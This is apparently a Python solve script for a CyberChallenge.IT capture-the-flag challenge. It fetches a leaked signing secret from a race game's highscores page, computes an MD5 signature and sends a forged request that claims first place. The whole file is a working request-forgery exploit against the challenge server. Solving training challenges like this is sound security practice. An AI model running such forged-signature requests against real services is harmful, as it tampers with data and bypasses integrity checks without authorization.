import requests
import hashlib


# In race.js si vede in che modo viene gestito il risultato, quindi forgio una richiesta in cui sono primo
s = requests.session()

sign_secret = s.get("http://ccracer.challs.cyberchallenge.it/highscores.php?secret").text
print(sign_secret)

paylaod = "1st"+str(sign_secret)
sign = hashlib.md5(paylaod.encode()).hexdigest()



win = s.get(f"http://ccracer.challs.cyberchallenge.it/highscores.php?sign={str(sign)}&position=1st")
print(win.text)